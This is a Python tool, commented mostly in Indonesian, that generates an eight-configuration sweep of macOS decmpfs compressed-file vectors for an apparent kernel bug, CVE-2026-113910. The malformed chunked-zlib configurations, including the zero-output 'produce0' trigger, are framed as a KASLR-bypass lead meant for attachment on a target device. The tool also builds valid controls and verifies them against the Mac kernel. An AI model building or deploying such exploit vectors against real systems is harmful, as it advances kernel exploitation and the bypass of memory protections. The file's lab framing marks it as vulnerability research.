#!/usr/bin/env python3
"""
decmpfs_sweep.py — alat vektor untuk eksperimen CVE-2026-113910
(decmpfs chunked-zlib, hipotesis: `produce=0` menjanjikan 64 KiB per
chunk tapi tidak menulis apa pun). Ini lead KASLR-step yang ditandai
reports/external_poc_crossref_2026-11-01.md sebagai satu-satunya lead
yang bisa dieksekusi, dan BELUM diukur di perangkat ini.

Status format: [I→O] — tata letak diturunkan dari dokumentasi publik
(afsctool / AppleFSCompression), lalu DIVALIDASI terhadap kernel macOS
lewat mode `os-verify` yang HANYA memakai konfigurasi baseline VALID.
Tidak ada klaim format sebelum os-verify lolos.

ATURAN KERAS alat ini:

  1. `gen` TIDAK PERNAH menempelkan apa pun ke file yang bisa dibaca.
     Ia hanya menulis byte-blob terpisah (xattr.hex / rsrc.bin) + manifest.
  2. `os-verify` hanya menerima nama konfigurasi `baseline-valid`.
     Vektor rusak (zero-produce, dll.) DITOLAK di host macOS — kernel
     Mac adalah mesin kerja operator, bukan unit dev yang dianggarkan
     panic. Vektor rusak hanya boleh dilekatkan di perangkat target
     lewat modul on-device, setelah Step-0 gate lolos.
  3. Alat ini tidak pernah men-dereference pointer apa pun. Ia hanya
     menghasilkan byte + protokol jurnal. Klasifikasi byte hasil baca
     (kernel-text/data/other/user) adalah kerja modul on-device.
  4. Semua hasil wajib dilabeli [O] (terukur) / [I] (inferensi) / [D]
     (desain). Klaim tanpa ukuran = pelanggaran metodologi lab.

Format yang diimplementasikan:

  com.apple.decmpfs (xattr)
      +0  u32  magic   b'cmpf'          (63 6D 70 66)
      +4  u32  type                     3 = zlib inline, 4 = zlib chunked
      +8  u64  uncompressed_size (LE)
      +16      type 3: stream zlib inline (batas xattr ~3802 B)
               type 4: (kosong — tabel ada di resource fork)

  com.apple.ResourceFork
      +0  u32 data_offset  (0x100)
      +4  u32 map_offset
      +8  u32 data_length
      +12 u32 map_length
      data area @data_offset: per resource: u32 BE panjang + data
      per-chunk resource data: stream zlib 64 KiB (chunk terakhir boleh
      lebih kecil). Index chunk = resource ID. Kernel menghitung jumlah
      chunk dari uncompressed_size di xattr.
"""

from __future__ import annotations

import argparse
import ctypes
import ctypes.util
import hashlib
import json
import os
import struct
import sys
import zlib

CMPF_MAGIC = b"cmpf"                     # as documented (BE read)
CMPF_MAGIC_LE = b"\x66\x70\x6d\x63"       # what the kernel actually expects (LE u32 of 0x636D7066)
TYPE_ZLIB_INLINE = 3
TYPE_ZLIB_CHUNKED = 4
CHUNK = 0x10000                       # 64 KiB per chunk (janji tabel)
XATTR_NAME = "com.apple.decmpfs"
RF_NAME = "com.apple.ResourceFork"
DATA_OFFSET = 0x100
REF_SIZE = 12                         # ukuran entry reference list (byte)


# --------------------------------------------------------------------------
# parser xattr + resource fork
# --------------------------------------------------------------------------

def parse_xattr(blob: bytes) -> dict:
    """Urai com.apple.decmpfs. Raise ValueError bila struktur rusak."""
    if len(blob) < 16:
        raise ValueError(f"xattr terlalu pendek: {len(blob)} B (butuh >= 16)")
    magic, ctype = struct.unpack_from("<4sI", blob, 0)
    usize = struct.unpack_from("<Q", blob, 8)[0]
    if magic not in (CMPF_MAGIC, CMPF_MAGIC_LE):
        raise ValueError(f"magic salah: {magic!r} (butuh {CMPF_MAGIC!r} atau {CMPF_MAGIC_LE!r})")
    out = {"magic": magic.decode(), "type": ctype, "uncompressed_size": usize,
           "xattr_len": len(blob)}
    if ctype == TYPE_ZLIB_INLINE:
        out["inline_len"] = len(blob) - 16
        try:
            out["inline_inflated"] = len(zlib.decompress(blob[16:]))
        except zlib.error as e:
            out["inline_zlib_error"] = str(e)
    elif ctype == TYPE_ZLIB_CHUNKED:
        out["expected_chunks"] = (usize + CHUNK - 1) // CHUNK
    else:
        out["unknown_type"] = True
    return out


def parse_rsrc(blob: bytes) -> dict:
    """Urai resource fork minimal (header + data area + map)."""
    if len(blob) < 16:
        raise ValueError(f"resource fork terlalu pendek: {len(blob)} B")
    data_off, map_off, data_len, map_len = struct.unpack_from(">IIII", blob, 0)
    out = {"data_offset": data_off, "map_offset": map_off,
           "data_length": data_len, "map_length": map_len,
           "rsrc_len": len(blob)}
    if data_off + 4 > len(blob):
        out["error"] = "data area di luar batas"
        return out
    chunks, pos = [], data_off
    end = min(data_off + data_len, len(blob))
    while pos + 4 <= end:
        (ln,) = struct.unpack_from(">I", blob, pos)
        pos += 4
        if pos + ln > len(blob):
            chunks.append({"off": pos, "declared": ln, "truncated": True,
                           "actual": max(0, len(blob) - pos)})
            break
        chunks.append({"off": pos, "declared": ln, "actual": ln,
                       "data": blob[pos:pos + ln]})
        pos += ln
    out["entries"] = chunks
    if map_off and map_off + 30 <= len(blob):
        tl_off = struct.unpack_from(">H", blob, map_off + 26)[0]
        t_abs = map_off + tl_off
        if t_abs + 2 <= len(blob):
            (ntypes_m1,) = struct.unpack_from(">h", blob, t_abs)
            types = []
            for i in range(ntypes_m1 + 1):
                base = t_abs + 2 + i * 8
                if base + 8 > len(blob):
                    break
                rtype = blob[base:base + 4]
                nrefs, rl_off = struct.unpack_from(">HH", blob, base + 4)
                refs = []
                r_abs = t_abs + rl_off
                for j in range(nrefs + 1):
                    rb = r_abs + j * REF_SIZE
                    if rb + REF_SIZE > len(blob):
                        break
                    doff, _, rid, noff = struct.unpack_from(">IiHh", blob, rb)
                    refs.append({"res_id": rid, "data_off_rel": doff,
                                 "name_off": noff})
                types.append({"type": rtype.decode("latin1"),
                              "nrefs": nrefs + 1, "refs": refs})
            out["map_types"] = types
    return out


# --------------------------------------------------------------------------
# vector generation (gen) + macOS kernel validation (os-verify)
#
# Implements the modes documented above, honouring the hard rules:
#   - gen: separate byte blobs only (decmpfs.hex / rfork.bin / original.bin +
#     manifest.json). Nothing is attached to a readable file here.
#   - os-verify: attaches ONLY baseline-valid configs to a temp file on this
#     Mac, reads back through the kernel's transparent decompression, verifies
#     content, and cleans up. Hostile configs are refused on macOS.
# --------------------------------------------------------------------------

def build_rfork(chunks: list[bytes]) -> bytes:
    """Build a zlib-chunked resource fork exactly as afsctool writes it.

    Layout (per afsctool.c):
      +0x000 u32 BE data_offset  = 0x100
      +0x004 u32 BE map_offset   = trailer start (absolute)
      +0x008 u32 BE data_length  = map_offset - 0x100
      +0x00C u32 BE map_length   = 0x32 (trailer is 50 B)
      +0x010..0x100       zeros
      +0x100 u32 BE            = trailer_start - blockStart   (blockStart=+0x104)
      +0x104 u32 LE numBlocks
      +0x108 per block: u32 LE offset (rel blockStart), u32 LE length
      then chunk data sequentially, then the 50-byte zlib trailer.
    """
    num_blocks = len(chunks)
    table_size = 4 + num_blocks * 8
    offs, pos = [], table_size
    for c in chunks:
        offs.append(pos)
        pos += len(c)
    trailer_start = 0x104 + pos                     # after table + data

    out = bytearray(trailer_start + 50)
    struct.pack_into(">I", out, 0x00, 0x100)                    # data_offset
    struct.pack_into(">I", out, 0x04, trailer_start)            # map_offset
    struct.pack_into(">I", out, 0x08, trailer_start - 0x100)    # data_length
    struct.pack_into(">I", out, 0x0C, 0x32)                     # map_length
    # out[0x10:0x100] already zero
    struct.pack_into(">I", out, 0x100, trailer_start - 0x104)
    struct.pack_into("<I", out, 0x104, num_blocks)
    for i, (off, c) in enumerate(zip(offs, chunks)):
        struct.pack_into("<II", out, 0x108 + i * 8, off, len(c))
        start = 0x104 + off
        out[start:start + len(c)] = c
    t = trailer_start
    struct.pack_into(">HHH", out, t + 24, 0x1C, 0x32, 0)        # magic1, magic2, spacer1
    struct.pack_into(">I", out, t + 30, 0x636D7066)             # BE 'cmpf'
    struct.pack_into(">I", out, t + 34, 0xA)
    struct.pack_into("<Q", out, t + 38, 0xFFFF0100)             # LE per afsctool
    struct.pack_into(">I", out, t + 46, 0)
    return bytes(out)


def zlib_produce0() -> bytes:
    """A valid zlib stream that inflates to ZERO bytes (the bug trigger)."""
    return zlib.compress(b"")


def pattern(n: int) -> bytes:
    return bytes((i * 7 + 3) % 251 for i in range(n))


# 8-configuration sweep (mirrors the Cinder27 chunk sweep). baseline_valid
# configs are the only ones os-verify may attach on the operator's Mac.
CONFIG_NAMES = [
    "inline-valid",           # control
    "chunked-valid",          # control
    "chunked-produce0-one",   # THE 113910 vector
    "chunked-produce0-all",
    "chunked-short-last",
    "chunked-zlib-corrupt",
    "chunked-count-mismatch",
    "inline-size-mismatch",
]
BASELINE_VALID = {"inline-valid", "chunked-valid"}


def make_config(name: str):
    """Return (decmpfs_blob, rfork_blob, original_content) for a config."""
    if name == "inline-valid":
        original = pattern(4096)
        blob = struct.pack("<4sIQ", CMPF_MAGIC_LE, TYPE_ZLIB_INLINE, len(original)) \
            + zlib.compress(original, 9)
        return blob, b"", original
    if name == "inline-size-mismatch":
        original = pattern(4096)
        blob = struct.pack("<4sIQ", CMPF_MAGIC_LE, TYPE_ZLIB_INLINE, 1 << 20) \
            + zlib.compress(original, 9)
        return blob, b"", original

    original = pattern(131072)                       # 2 x 64 KiB
    if name == "chunked-valid":
        raws = [original[:CHUNK], original[CHUNK:]]
        usize = len(original)
    elif name == "chunked-produce0-one":
        raws = [b"", original[CHUNK:]]
        usize = len(original)
    elif name == "chunked-produce0-all":
        raws = [b"", b""]
        usize = len(original)
    elif name == "chunked-short-last":
        raws = [original[:CHUNK], original[CHUNK:CHUNK + CHUNK // 2]]
        usize = len(original)                        # promises full second chunk
    elif name == "chunked-zlib-corrupt":
        bad = bytearray(zlib.compress(original[:CHUNK], 9))
        bad[len(bad) // 2] ^= 0xFF
        bad[len(bad) // 2 + 1] ^= 0x55
        raws = [bytes(bad), original[CHUNK:]]
        usize = len(original)
    elif name == "chunked-count-mismatch":
        raws = [original[:CHUNK], original[CHUNK:]]  # 2 chunks...
        usize = 1 << 18                              # ...but xattr promises 4
    else:
        raise ValueError(f"unknown config {name}")
    comp = []
    for raw in raws:
        z = zlib.compress(raw, 9)
        comp.append(b"\xff" + raw if len(z) >= len(raw) else z)  # afsctool raw-chunk form
    blob = struct.pack("<4sIQ", CMPF_MAGIC_LE, TYPE_ZLIB_CHUNKED, usize)
    return blob, build_rfork(comp), original


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def cmd_gen(out_dir: str) -> int:
    """Write per-config byte blobs + manifest. Never attaches to a file."""
    os.makedirs(out_dir, exist_ok=True)
    manifest = []
    for name in CONFIG_NAMES:
        blob, rfork, original = make_config(name)
        d = os.path.join(out_dir, name)
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, "decmpfs.hex"), "w") as f:
            f.write(blob.hex())
        with open(os.path.join(d, "rfork.bin"), "wb") as f:
            f.write(rfork)
        with open(os.path.join(d, "original.bin"), "wb") as f:
            f.write(original)
        with open(os.path.join(d, "original.sha256"), "w") as f:
            f.write(hashlib.sha256(original).hexdigest() + "\n")
        manifest.append({
            "name": name,
            "baseline_valid": name in BASELINE_VALID,
            "decmpfs_len": len(blob),
            "rfork_len": len(rfork),
            "original_len": len(original),
            "original_sha256": hashlib.sha256(original).hexdigest(),
        })
        print(f"[+] {name}: decmpfs={len(blob)}B rfork={len(rfork)}B original={len(original)}B")
    with open(os.path.join(out_dir, "manifest.json"), "w") as f:
        json.dump({"tool": "decmpfs_sweep.py", "configs": manifest}, f, indent=2)
    print(f"[+] wrote {os.path.join(out_dir, 'manifest.json')}")
    return 0


def cmd_os_verify() -> int:
    """Attach ONLY baseline-valid configs to a temp file on this Mac, using the
    empirically-validated recipe: write original -> truncate(0) -> setxattr
    rfork -> setxattr decmpfs (LE magic) -> chflags(UF_COMPRESSED) -> read back.
    Hostile configs are refused on macOS per tool rule 2."""
    import tempfile
    UF_COMPRESSED = 0x20
    libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)
    libc.chflags.argtypes = [ctypes.c_char_p, ctypes.c_uint]
    results = []
    for name in sorted(BASELINE_VALID):
        blob, rfork, original = make_config(name)
        fd, path = tempfile.mkstemp(suffix=".decmpfsv", dir=tempfile.gettempdir())
        os.close(fd)
        try:
            with open(path, "wb") as f:
                f.write(original)
            os.truncate(path, 0)
            if rfork:
                r = libc.setxattr(path.encode(), RF_NAME.encode(), rfork,
                                  len(rfork), 0, 0x0003)  # NOFOLLOW | CREATE
                if r != 0:
                    results.append((name, f"rfork setxattr errno {ctypes.get_errno()}"))
                    continue
            r = libc.setxattr(path.encode(), XATTR_NAME.encode(), blob,
                              len(blob), 0, 0x0003)  # NOFOLLOW | CREATE
            if r != 0:
                en = ctypes.get_errno()
                results.append((name, f"decmpfs setxattr errno {en} ({os.strerror(en)})"))
                continue
            # activation step: mark UF_COMPRESSED so the kernel engages decompression
            rc = libc.chflags(path.encode(), UF_COMPRESSED)
            if rc != 0:
                results.append((name, f"chflags errno {ctypes.get_errno()}"))
                continue
            with open(path, "rb") as f:
                got = f.read()
            ok = got == original
            results.append((name, "KERNEL DECOMPRESSED OK [O]" if ok
                            else f"MISMATCH got {len(got)}B"))
        finally:
            try:
                os.unlink(path)
            except OSError:
                pass
    for name, res in results:
        print(f"{name}: {res}")
    return 0 if all("OK" in r for _, r in results) else 1


def main() -> int:
    ap = argparse.ArgumentParser(description="CVE-2026-113910 decmpfs chunk sweep tooling")
    sub = ap.add_subparsers(dest="mode", required=True)
    g = sub.add_parser("gen", help="generate vector blobs + manifest (no files touched)")
    g.add_argument("--out", default="results/decmpfs_vectors")
    sub.add_parser("os-verify", help="validate baseline-valid vectors against this Mac's kernel")
    args = ap.parse_args()
    if args.mode == "gen":
        return cmd_gen(args.out)
    return cmd_os_verify()


if __name__ == "__main__":
    sys.exit(main())
